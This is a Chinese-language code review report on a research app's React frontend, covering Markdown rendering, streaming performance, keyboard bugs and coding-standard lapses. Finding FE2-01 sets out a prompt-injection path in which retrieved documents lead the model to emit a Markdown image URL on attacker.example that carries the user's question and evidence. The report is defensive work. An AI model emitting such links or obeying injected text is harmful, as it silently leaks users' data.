# 前端快速搜索、追问页面与通用组件（含 Markdown 渲染）审查报告

审查对象：`frontend/src/Pages/Search/**`、`Pages/SearchPage.tsx`、`Pages/FollowUp/**`、`Components/**`、`Lib/{MarkdownHighlights,Mermaid,References,Records,Captions,FigurePreview,ImagePng,HttpUrl,RunRefusal}.ts`。仓库 HEAD 76380914。只读审查，未运行任何构建或服务。

## 摘要

| 严重度 | 条数 |
| --- | --- |
| P0 | 0 |
| P1 | 1 |
| P2 | 8 |
| P3 | 8 |

整体评价：没有发现脚本注入类 XSS。Markdown 不允许原始 HTML，Mermaid 用 strict 模式，React 19 会拦截 `javascript:` 的 href。最需要处理的是 Markdown 对任意远程 `<img>` 的放行，它是一条数据外泄通道。其余问题集中在三处：流式回答每个 token 都触发整页重渲染；证据卡片的键盘事件冒泡；DR 目录的标题 id 与 `readOutline` 不一致。

## 发现

### [FE2-01] P1 · 安全 · Markdown 渲染放行任意远程图片，模型输出可经图片地址外泄数据

- 位置：`frontend/src/Components/Markdown.tsx:360-367`
- 证据：
  ```tsx
  img: ({ node: _node, src, alt, ...props }) =>
    typeof src === "string" && src.length > 0 ? (
      <ImagePreview source={src} alt={alt}>
        <img {...props} src={src} alt={alt ?? ""} />
  ```
  `urlTransform` 保持 react-markdown 默认值，默认允许 `http(s)` 的 `src`。前端 `index.html`、`src/Lib/Server/Frontend.ts` 和 Electron 壳里都没有 CSP（`grep img-src|Content-Security-Policy` 只命中 `desktop/src/loading.ts` 的加载页）。
- 调用链：`AnswerView`、`FollowUpThread`、DR `ReportView` 都把 LLM 输出交给 `<Markdown>`。检索到的论文正文、网页全文是不可信文本。其中的提示注入可以让模型输出 `![](https://attacker.example/p.png?q=<用户问题或证据摘录>)`。浏览器渲染时会自动请求该地址，对方由此拿到查询参数、IP 和 Referer。
- 后果：用户的研究问题和证据内容被静默外发。
- 现状核对：提示词（`AnswerPrompt.ts`、`FollowUpPrompt.ts`、`LanguageStyleRules.ts`）里没有禁止图片的规则，后端也没有剥离 `![` 的清洗。
- 建议：
  1. `Markdown` 的 `img` 只接受同源 `/api/` 路径、`blob:` 或 `data:image/`。其他地址退化为 `alt` 文本，或渲染成一个不自动加载的链接。
  2. 在 Hono 静态文件头和 Electron 会话里加 CSP：`img-src 'self' data: blob:`。
  3. 先确认 `Pages/Papers/Detail.tsx` 和 `Features/Discourse/PassageWithFunctions.tsx` 是否依赖 Markdown 里的外部图片。测试里没有此类用例。
- 置信度：中。需要提示注入才能触发，但在渲染侧没有任何拦截。

### [FE2-02] P2 · 性能 · 流式回答每个 token 重渲染整页并重新解析整篇 Markdown

- 位置：`frontend/src/Pages/SearchPage.tsx:56-69`；`frontend/src/Components/Markdown.tsx:427`
- 证据：
  ```tsx
  const { queryId, title, statusStep, ..., answer, done, cancelled, error } = useQueryStore();
  const { concepts, aspects, rationaleNotice, reset, applyEvent } = useQueryStore();
  ...
  rehypePlugins={[rehypeKatex, rehypeCaptions]}
  ```
- 分析：
  - `useQueryStore()` 不带 selector，订阅整个 store。`answer_delta` 每次都 `set` 新状态（`QueryStore.ts:119-123`），所以 `SearchPage` 每个 token 重渲染一次。
  - `evidencePanel` 是每次渲染新建的 JSX，`EvidencePanel` 没有 `memo`，于是 `EvidencePanel` 及其 `Virtuoso` 的 `itemContent` 也每个 token 重新执行。`EvidenceRow` 有 `memo`，卡片本身不重绘，但 `listing = JSON.stringify(...)`、`functionCounts` 等仍在跑。
  - `Markdown` 的 `content` 每次都变，`remark-gfm`、`remark-math`、`rehype-katex` 对整篇文本重新解析。
  - `rehypePlugins` 是每次渲染新建的数组字面量，react-markdown 10 每次渲染都会重新构建 unified 处理器。
  - 追问回答（`useFollowUps.update` 每个 delta 一次 `setTurns`）同样重解析当前回答。
- 影响：回答越长越卡，与「证据展示不被回答生成阻塞」的 SLO 相冲。
- 建议：
  1. `SearchPage` 改用带 selector 的订阅（`useShallow`），把 `answer` 只交给 `AnswerView`。
  2. 给 `EvidencePanel` 加 `memo`。
  3. 把 `rehypePlugins` 提到模块常量。
  4. 在 store 或 hook 里把 `answer_delta` 用 `requestAnimationFrame` 合并后再 `set`。
- 置信度：中。重渲染链路已确认，具体卡顿程度需用 `TRACE` 或 React Profiler 实测。

### [FE2-03] P2 · Bug · 证据卡片内按钮按 Enter 会同时触发整卡的打开或勾选

- 位置：`frontend/src/Pages/Search/EvidenceCard.tsx:75-87`，同类：`frontend/src/Components/ReferenceEntry.tsx:55-56`
- 证据：
  ```tsx
  <article role={toggle != null ? "checkbox" : "button"} tabIndex={0}
    onClick={toggle ?? onOpen}
    onKeyDown={(event) => {
      if (event.key === "Enter") (toggle ?? onOpen)();
  ```
  卡片内部有 Inspect、Open、Copy 三个 `<button>`，它们的 `onClick` 调了 `stopPropagation()`，但没有拦截 `keydown`。
- 触发：键盘聚焦到卡片内的「复制」或「打开」按钮并按 Enter。`keydown` 冒泡到 `article`，卡片的 `onOpen` 被调用，侧栏打开。在勾选论文模式下，卡片的 `toggle` 被调用，选中状态被翻转。随后浏览器再触发按钮自己的 click。Inspect 按钮上则 `onOpen` 被调用两次。
- 旁证：同一目录的 `EvidenceRationale.tsx:62-64` 对 `<details>` 已经对 Enter 和空格做了 `stopPropagation`，说明这类冒泡是已知问题，但卡片本体漏了。
- 建议：在 `onKeyDown` 开头加 `if (event.target !== event.currentTarget) return;`。`ReferenceEntry` 做同样处理，其中的 Markdown 链接 Enter 也会冒泡。
- 置信度：高。

### [FE2-04] P2 · Bug · 渲染出的标题 id 不去重，与 `readOutline` 的去重 id 不一致，目录跳转失效

- 位置：`frontend/src/Components/Markdown.tsx:280-282, 369-382`；`frontend/src/Lib/Outline.ts:32-38`
- 证据：
  ```ts
  // Outline.ts
  const base = headingSlug(text);
  const count = seen.get(base) ?? 0; seen.set(base, count + 1);
  entries.push({ ..., id: count === 0 ? base : `${base}-${count}` });
  // Markdown.tsx
  h2: ... <h2 id={headingId(children)}>
  ```
  `headingId` 只返回 `headingSlug(text)`，不做重名后缀。
- 触发：报告里出现两个同名标题。`readOutline` 把 h1 到 h3 一起计数，所以 h3「背景」出现在 h2「背景」之前也会触发。
- 后果：`ReportView.tsx:144, 396, 437` 用 `document.getElementById(entry.id)` 找 `slug-1`，DOM 里只有两个同为 `slug` 的 id，找不到。目录点击无反应，滚动高亮用 `continue` 跳过该项。
- 另一个不一致：`readOutline` 对原始 markdown 行求 slug，渲染侧对渲染后文本求 slug。标题含 `[文本](url)` 时二者不同。围栏识别也只处理 ``` 而不处理 `~~~`。
- 建议：让 Markdown 的标题渲染与 `readOutline` 共用同一份去重计数，例如在 `Markdown` 内按渲染顺序给 `headingId` 加后缀，或由 `readOutline` 返回的 id 列表驱动渲染。
- 置信度：高（两处代码都已读，不一致可直接对照）。

### [FE2-05] P2 · Bug · 追问重连依赖的 SSE 缓冲会丢事件，重连后答案残缺（跨范围，后端 `TaskRegistry`）

- 位置：前端 `frontend/src/Pages/FollowUp/Turn.ts:115-117`（`answer_delta` 一律追加）；后端 `src/Lib/Pipeline/TaskRegistry.ts:94-98`，`src/Routes/FollowUps.ts:162-166`
- 证据：
  ```ts
  if (task.recentEvents.length > MAX_BUFFER * 2) {   // 1000
    task.recentEvents = task.recentEvents.slice(-MAX_BUFFER); // 只留 500
  ```
  追问任务使用默认的 `buffered`，路由注释写「答案由 deltas 重建」。
- 触发：追问回答超过 1000 个事件（`answer_delta`、tool 状态、`evidence`、`progress` 合计，长回答或多工具调用都会达到）后，刷新页面或断线重连。缓冲被截成最近 500 条。早期的 `evidence`、`status tool` 和前半段 `answer_delta` 全部丢失。`useFollowUps` 加载时存储的答案为空（运行中不落库），于是前端显示残缺回答，引用 chip 也找不到证据。
- 违反：教训 #74（多步契约在每条退出路径走完），也违反原则 7 的流式契约。
- 建议：追问答案在运行中增量落库，重连时先给出已存内容再续流，或者让缓冲对 `answer_delta` 做合并。同时在前端 `answer_delta` 处理 `data.replay` 的语义，和 `QueryStore` 对齐。
- 置信度：中。截断逻辑已确认，实际触发所需事件量应实测。

### [FE2-06] P2 · Bug · 加载历史运行时 `getQuery` 失败被静默吞掉，问题文本为空并随「转深度研究」丢失

- 位置：`frontend/src/Pages/SearchPage.tsx:240-258, 616`
- 证据：
  ```tsx
  setQuestion("");
  ...
  void api.getQuery(routeQueryId).then(...).catch(() => undefined);
  ```
  失败时 `question` 保持 `""`。
- 后果：页头标题回退为空串。`onDeepResearch={(asked) => navigate("/dr", { state: { question: asked } })}` 在 `AnswerView` 里传入的是 `question`。用户点「转深度研究」时，空问题被传给 DR 页。
- 违反：CLAUDE.md「错误处理」，禁止空 `catch`，降级须 warn。
- 建议：`catch` 里至少 `console.warn` 并向用户显示可重试的提示。`question` 为空时禁用「转深度研究」，或回退使用已存的 `title`。
- 置信度：高。

### [FE2-07] P2 · 规范 · 未读证据解释失败被完全吞掉，用户看不到失败

- 位置：`frontend/src/Pages/Search/useExplainUnread.ts:51-55`
- 证据：
  ```ts
  onError: () => { /* best-effort */ },
  ...
  .catch(() => undefined)
  ```
- 分析：`onError` 为空函数，外层 `.catch(() => undefined)` 吞掉所有异常，也包括 `applyEvent` 里抛出的编程错误。失败后 `explaining` 回到 false，卡片仍无说明，界面没有任何提示。「best-effort」是有意的降级，但规范要求每次降级都要 warn。
- 建议：在 `onError` 和 `catch` 中 `console.warn`（保留 `isAbortLike` 排除），必要时给面板一个轻量的失败提示。
- 置信度：高。

### [FE2-08] P2 · 规范 · `SearchPage.tsx` 681 行，超过 600 行上限

- 位置：`frontend/src/Pages/SearchPage.tsx`（共 681 行）
- 分析：运行生命周期（流、恢复、取消、重跑）、布局和证据面板装配都在一个文件里。`EvidencePanel.tsx` 为 576 行，也接近上限。
- 建议：把 133-250 行的流与恢复逻辑抽成 `useQueryRun` 之类的 hook。证据面板的 `actions` 与布局派生值（`listLayout`、`evidenceMain` 等）也可拆出。
- 置信度：高。

### [FE2-09] P2 · 规范 · SSE 数据用 `as unknown as` 绕过 Zod，且已有现成 schema

- 位置：`frontend/src/Pages/FollowUp/Turn.ts:110`
- 证据：
  ```ts
  const item = citedEvidence(data as unknown as FollowUpEvidence);
  ```
- 分析：后端已有 `followUpEvidenceSchema`（`src/Types/FollowUp.ts`），前端 `@/Types` 可直接引用。此处 SSE 事件数据没经过校验，而 `citedEvidence` 内的 `citedRecord` 又对 `reference` 做手工字段读取。字段缺失时不会在入口报错，而是在渲染时才出问题。`QueryStore.ts` 里 `evidence` 事件也有同样的 `data as unknown as EvidenceEvent`，不在本范围。
- 违反：CLAUDE.md「禁止模式」`as unknown as T`、外部数据入口 `schema.parse` 一次。
- 建议：`const parsed = followUpEvidenceSchema.safeParse(data)`，失败时 `console.warn` 并忽略该事件。
- 置信度：高。

### [FE2-10] P3 · 规范 · `DatabaseRecordView` 的 `JSON.parse(...) as Json`、静默 `catch` 与多处断言

- 位置：`frontend/src/Components/DatabaseRecordView.tsx:25-31, 131, 251, 377`
- 证据：
  ```ts
  try { return JSON.parse(text) as Json; } catch { return text; }
  ...
  <Primitive value={unwrap(item) as string | number | boolean | null} .../>
  const section = item as Record<string, unknown>;
  ```
- 分析：
  - `JSON.parse(...) as Json` 和 `catch { return text }` 都是「禁止模式」。回退到纯文本有设计意图，因为 provider 存的字段有些不是 JSON，但应该有 `warn` 或用一个 `jsonValueSchema` 解析。
  - 131 行是因为 `isPrimitive(unwrap(item))` 不能收窄 `unwrap(item)`。先 `const value = unwrap(item)` 再判断即可免去断言。
  - 377 行用 `asRecord(item)` 代替。
- 置信度：高。

### [FE2-11] P3 · Bug · Markdown 里的链接没有 `target` 和 `rel`，网页模式下点击会离开 SPA

- 位置：`frontend/src/Components/Markdown.tsx:359-413`（`components` 里没有 `a`）
- 分析：论文正文由 `ArticleHtmlCleaning` 转成带链接的 Markdown（`[label](<href>)`）。它会出现在 `SourceInspector` 和 `PassageWithFunctions` 的 Markdown 中，LLM 回答和报告里也可能有链接。默认 `<a>` 在当前窗口导航。Electron 里 `will-navigate` 会转到系统浏览器，所以桌面端没问题。网页部署下整个页面跳走，内存中的运行状态丢失。
- 建议：加 `a` 组件：`target="_blank" rel="noopener noreferrer"`。
- 置信度：中（取决于是否支持网页部署）。

### [FE2-12] P3 · Bug · 证据卡片「打开」直接 `window.open(item.externalUrl)`，没有协议校验

- 位置：`frontend/src/Pages/Search/EvidenceCard.tsx:197-203`
- 证据：
  ```tsx
  window.open(item.externalUrl ?? undefined, "_blank", "noopener,noreferrer");
  ```
- 分析：`externalUrl` 取自 `landingPageUrl`（`OpenAlex oa_url`、Europe PMC `fullTextUrl` 等外部 API 数据）。`<a href>` 有 React 19 的 `javascript:` 拦截，`window.open` 没有。Electron 的 `setWindowOpenHandler` 只放行 `http(s)`，所以桌面端是安全的。网页部署下一旦 URL 为 `javascript:`，就可能在新窗口里执行。`Lib/HttpUrl.ts` 里已有 `isHttpUrl`。
- 建议：用 `isHttpUrl(item.externalUrl)` 过滤后再渲染该按钮。
- 置信度：低（来源是学术 API，实际出现的概率很小）。

### [FE2-13] P3 · 原则 5 · `Markdown.tsx` 内重复构造引用预览

- 位置：`frontend/src/Components/Markdown.tsx:138-148` 与 `211-223`
- 分析：`renderNumberedCitations` 和 `renderCitations` 的 `reportRef` 分支各写了一份相同的 `asRecord(detail)`，取 `journal`、`year`、`quartile`、`content.slice(0,160)`。`ReportReferenceDetail` 本来就带这些字段（`References.ts`），不必再经 `asRecord` 取值。
- 建议：抽一个 `previewOfReference(ref)`，两处共用。
- 置信度：高。

### [FE2-14] P3 · 原则 5/13 · 两处各自解析 SVG 的 viewBox，其一用正则

- 位置：`frontend/src/Components/MermaidFigure.tsx:73-78`；`frontend/src/Lib/FigurePreview.ts:3-17`
- 证据：
  ```ts
  /\bviewBox="\s*[-\d.]+\s+[-\d.]+\s+([\d.]+)\s+[\d.]+\s*"/u.exec(svg)
  ```
- 分析：`FigurePreview.svgSize` 已用 `DOMParser` 读取 viewBox，`MermaidFigure` 再用正则读一遍。正则要求属性必须是双引号，且不接受逗号分隔的 viewBox，二者行为不一致。
- 建议：`readableMinWidth` 复用 `svgPreview` 返回的 `width`，或把 `svgSize` 导出共用。
- 置信度：高。

### [FE2-15] P3 · 原则 5 · `localStorage` 读写在本范围内有四份拷贝，且都静默吞错

- 位置：`frontend/src/Pages/Search/Composer.tsx:24-62`（两对）；`frontend/src/Pages/Search/EvidencePanel.tsx:560-576`；`frontend/src/Components/SourcePanel.tsx` 的 `readWidth`、`writeWidth`
- 分析：每份都是 `try { localStorage... } catch { /* private window */ }`。意图写在注释里，但仍是规范禁止的「空 `catch`」。项目没有共享的存储工具，`Libraries.ts`、`Theme.ts` 等处也各写了一份。
- 建议：建 `Lib/Storage.ts`，提供 `readStored(key, parse, fallback)` 和 `writeStored(key, value)`，在存储不可用时统一 `warn` 一次。
- 置信度：高。

### [FE2-16] P3 · Bug · 自定义 `td`、`th` 丢弃了 GFM 表格列对齐

- 位置：`frontend/src/Components/Markdown.tsx:410-411`
- 证据：
  ```tsx
  td: ({ children }) => <td className={cellClass(children)}>...</td>,
  th: ({ children }) => <th ...>
  ```
- 分析：remark-gfm 把 `|---:|` 转成 `align` 属性（hast `align`），自定义组件只取 `children`，对齐信息丢失。LLM 常用 `---:` 给数值列右对齐。
- 建议：组件里透传 `align`（`style={{ textAlign: align }}`）。
- 置信度：中。需要看一次渲染输出确认 `align` 是否确实到达组件的 props。

### [FE2-17] P3 · 教训 #41/#43 · 运行日志和预览文字被随意截断

- 位置：`frontend/src/Pages/SearchPage.tsx:156-159`；`frontend/src/Components/Markdown.tsx:147, 197, 200, 221`
- 证据：
  ```tsx
  setStatusLines((current) => [...current.slice(-9), detail]);
  snippet: ... content.slice(0, 160)
  ```
- 分析：
  - 日志只保留最近 10 行，而 `RunStatusPanel` 按钮上显示 `lines.length`，所以计数永远不超过 10，容易被理解为总步数。
  - 引用悬浮卡的摘要按 UTF-16 码元 `slice(0,160)`，会把代理对切成半个字符，也会切在单词中间。卡片本来就有 `line-clamp-3`，CSS 会负责截断。
- 建议：日志保留全部（条数很小），或明确改成「最近 N 条」。摘要不切片，交给 `line-clamp`；若要限长，按码点切。
- 置信度：中。

### [FE2-18] P3 · Bug · 追问在收到 `init` 前取消，只改本地状态，后端继续运行

- 位置：`frontend/src/Pages/FollowUp/useFollowUps.ts:108-114`；`frontend/src/Pages/FollowUp/Turn.ts:115-118`
- 证据：
  ```ts
  update(turn.key, { type: "status", data: { step: "cancelled" } });
  if (queryId == null || turn.id == null) return;
  ```
- 分析：`turn.id` 要等 `status init` 才有，此前点取消只在本地把状态改成 `cancelled`，流不会中止，后端也不会取消。随后到达的 `answer_delta` 和 `answer` 会让该轮重新变成 `done`（reducer 不检查当前状态）。同时 `running` 变成 false，输入框被解锁，用户再提问会收到后端的 409。窗口很短（`init` 是第一个事件），所以是 P3。
- 建议：`cancel` 在 `id == null` 时中止对应 `AbortController`（`watch` 里按 key 记录），并在 reducer 里忽略 `cancelled` 之后的 `answer_delta`。
- 置信度：中。

## 已检查未发现问题的方面

- **XSS**：
  - react-markdown 没有启用 `rehype-raw`，原始 HTML 作为文本显示。
  - `dangerouslySetInnerHTML` 只出现在 `MermaidFigure`，且 Mermaid 为 `securityLevel: "strict"`。`Features/Export/Figures.ts` 的导出路径也是 strict，`renderMermaid` 用串行队列保证配置不串。
  - `svgPreview` 的结果只放进 `<img src="data:image/svg+xml">`，脚本不会执行。
  - KaTeX 为默认 `trust: false`（`\href` 等被拦截），且 `strict: 'ignore'`。
  - 其余 `<a href>` 的来源都是后端构造或带 `https?://` 校验（`DatabaseRecordView.isUrl`），React 19 会拦截 `javascript:`。
- **外链**：`target="_blank"` 的 `<a>` 与 `window.open` 在 Electron 里都经过 `desktop/src/navigation.ts`，只放行 http(s) 并走系统浏览器。`AuthenticatedMedia.tsx` 的 `window.open` 带 `noopener`。
- **请求竞态**：
  - `SearchPage` 加载历史运行的 effect 有 `cancelled` 标志，也有 `ownsStream` 防止旧流写入新运行（`useRunStream` 的 `owns`、`identify`）。
  - `useFollowUps` 的 effect 在 `queryId` 变化时置 `stale` 并中止全部 controller。
  - `MermaidFigure` 用 `cancelled` 标志忽略过期渲染。
  - `useExplainUnread` 在 `queryId` 变化时中止流并复位。
- **取消与资源**：`CitationChip`、`SourcePanel`、`RegenerateButton` 的定时器与监听器都有清理。`CollapsedMarkdown` 和 `ClampedAbstract` 的 `ResizeObserver` 会 `disconnect`。
- **长列表**：`EvidencePanel` 使用 `Virtuoso`，行组件 `EvidenceRow` 与 `RecordRow` 有 `memo`，`CollapsedMarkdown` 只渲染开头部分。`Markdown` 自身有 `memo`，并且 `components` 与 `remarkPlugins` 经 `useMemo` 稳定，Mermaid 不会因抽屉开合而重绘。
- **证据与回答并行**：证据由 `evidence` 事件先写入 store，`EvidencePanel` 不等待 `answer`。引用 chip 同时按 `contextId` 和 `[E<n>]` 的 rank 两条路径解析，流式阶段与定稿阶段都能对上编号。
- **前端路径规范**：本范围内没有 `../../src` 相对路径，`@backend/Lib` 与 `@/Types` 的用法符合约定。文件名均为 PascalCase。除 `SearchPage.tsx` 外没有文件超过 600 行。
- **国际化**：未发现硬编码的界面文案。`Resources.test.ts` 已约束中英键一致。
